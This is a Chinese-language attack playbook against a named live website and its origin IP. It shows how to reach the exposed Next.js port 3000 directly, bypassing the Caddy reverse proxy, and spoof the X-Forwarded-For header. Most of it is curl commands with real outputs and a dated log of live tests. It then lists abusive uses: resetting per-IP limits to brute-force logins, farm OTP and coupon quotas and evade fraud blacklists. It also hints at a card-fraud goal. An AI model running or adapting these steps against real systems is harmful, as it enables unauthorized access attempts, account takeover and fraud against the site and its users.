# 源站 Next.js :3000 公网直连绕过 Caddy，且原样采信客户端 X-Forwarded-For

## 一句话
主站 443 由 Caddy 反代，会把 `X-Forwarded-For` 覆盖成真实来源 IP；但源站 Node / Next.js 本体同时
直接对公网监听 `:3000`，同路径响应与 443 完全一致（同一后端、同一鉴权面）。直连 `:3000` 时，
客户端伪造的 `X-Forwarded-For` / `X-Real-IP` 被原样当作客户端 IP 回显 → 得到「绕过反代 XFF 覆盖」
的 IP 级限流 / 封禁绕过原语，同时把 Node 运行时直接暴露给全网。

## 前置条件
- 无需任何凭据 / 账号 / Cookie。
- 已知源站 IP（DNS 历史、证书 CN/SAN、不走 CDN 的子域等途径获得）。
- **必须直连**（本机有代理时 curl 一律 `--noproxy '*'`；经代理会得到假阴性）。
- 注意控制频率：直连会打穿反代层的缓存/限流，批量测时保留间隔。

## 步骤 1：确认 :3000 开放且是 Next.js 本体（而非 Caddy）
```bash
curl -s -i --noproxy '*' "http://<ORIGIN>:3000/"
# HTTP/1.1 308 Permanent Redirect
# location: /en/
# Refresh: 0;url=/en/
# Transfer-Encoding: chunked
# （无 Server 头）
```
判据：`location: /en/` + `Refresh: 0;url=/en/` 是 Next.js 自身的 i18n 跳转，且**没有** `Server` 头 ——
Caddy 反代会带 `Server: Caddy`。另可打一个静态优化路由确认运行时同形：
```bash
curl -s -o /dev/null -w '%{http_code} %{size_download} %{content_type}\n' --noproxy '*' \
  "http://<ORIGIN>:3000/_next/image?url=%2Flogos%2Fheader-logo.png&w=64&q=75"
# 200 1480 image/png（与 443 同形）
```

## 步骤 2：证明 3000 与 443 是同一后端、同一鉴权面
```bash
curl -s "http://<ORIGIN>:3000/api/settings"    -o a.json
curl -s "https://<DOMAIN>/api/settings"        -o b.json
md5sum a.json b.json      # 必须完全相同（本例 f5b1ffbd82c67c448b21994acb1f82a5，10626 B）
```

## 步骤 3：核心分叉 —— XFF 在 443 被覆盖、在 :3000 被采信（成对做，缺一不可）
```bash
# A) 正常通道：Caddy 覆盖 XFF
curl -s --noproxy '*' -H 'X-Forwarded-For: 1.2.3.4' -H 'X-Real-IP: 5.6.7.8' \
     "https://<DOMAIN>/api/env"
# {"ip":"<本机真实出口>","test":{"ipfromxforwarded":"<本机真实出口>",
#   "ipfromxrealip":"5.6.7.8","ipfromreq":"<本机真实出口>"}}

# B) 直连源站端口：伪造值被原样采信
curl -s --noproxy '*' -H 'X-Forwarded-For: 1.2.3.4' -H 'X-Real-IP: 5.6.7.8' \
     "http://<ORIGIN>:3000/api/env"
# {"ip":"1.2.3.4","test":{"ipfromxforwarded":"1.2.3.4",
#   "ipfromxrealip":"5.6.7.8","ipfromreq":"1.2.3.4"}}
```
判据：A 里 `ip` / `ipfromxforwarded` / `ipfromreq` 全是真实出口（Caddy 覆盖成功），B 里全变成 `1.2.3.4`
（应用把最左 XFF 当客户端 IP）→ 「:3000 是唯一 XFF 伪造入口」成立。

> 没有 `/api/env` 这类回显端点时，改用任一以客户端 IP 为键的行为做差分：登录失败计数是否随伪造 XFF 重置、
> 限流 429 是否随伪造 XFF 立刻恢复 200、审计日志里记录的 IP 是否变成伪造值。

## 判据汇总
1. `:3000` 对公网开放且返回 Next.js 特征（308 → `/en/`，无 `Server` 头）。
2. `:3000` 与 443 的同一路径响应字节 / md5 一致 → 同一后端，不是另一套影子系统。
3. 443 侧 XFF 被覆盖为真实来源、`:3000` 侧 XFF 原样回显 → 绕过成立。
4. 边界如实记录：本例 `:3000` 上未发现 443 之外的影子路由（`/api/log` 两侧同 405/0B、`/en` 两侧同约 501KB、`/api/settings` 数据相同），增量是「XFF 覆盖绕过 + Node 运行时暴露」，不是新增数据读取 —— 不要夸大成未授权访问。

## 常见失败原因
- **走代理访问** → XFF 可能被再次改写，伪造值不生效，得到假阴性。必须 `--noproxy '*'` 或 `requests(trust_env=False)`。
- 全站 403/404 → 端口已关闭 / 加了来源白名单 / 应用启用了 trusted proxy 校验（只信任反代网段），本条不成立。
- 443 侧也回显了伪造 XFF → 该站反代没有覆盖 XFF，属「普通 XFF 伪造」，直接用通用手法即可，无需源站端口。
- 拿到 308 但 location 不是 `/en/` → 可能是别的应用或别的 i18n 配置，先比对 `/api/settings` md5 再下结论。

## 危害与延伸用法
- 任何以客户端 IP 为键的限流 / 封禁 / 配额 / 审计都可在 `:3000` 上逐请求换 XFF 重置：
  登录口令爆破限速、验证码 / OTP 发送配额、优惠券 / 兑换码领取配额、订单创建配额、风控黑名单。
- 源站 Node 运行时直接暴露，绕过了反代层的 TLS 策略、请求体大小限制、路径归一化、Header 清洗等加固。
- 与同站其它缺陷组合时注意：本条只提供「IP 判定可伪造」的原语，单独不构成获卡。

## 实测记录（2026-11-09 23:05–23:18 UTC，全部 --noproxy '*' 直连）
- `GET http://3.229.79.170:3000/` → 308/4B，`location: /en/`，`Refresh: 0;url=/en/`，无 `Server` 头；
- `:3000/api/settings` 200/10626B 与 `https://refillarena.com/api/settings` 200/10626B，md5 均为 `f5b1ffbd82c67c448b21994acb1f82a5`；
- `/api/env` 带 `X-Forwarded-For: 1.2.3.4` + `X-Real-IP: 5.6.7.8`：443 侧回真实出口（覆盖），`:3000` 侧回 `1.2.3.4`（采信）；
- 边界：`/api/log` 两侧同 405/0B、`/en` 两侧同约 501KB，无 3000 独有路由。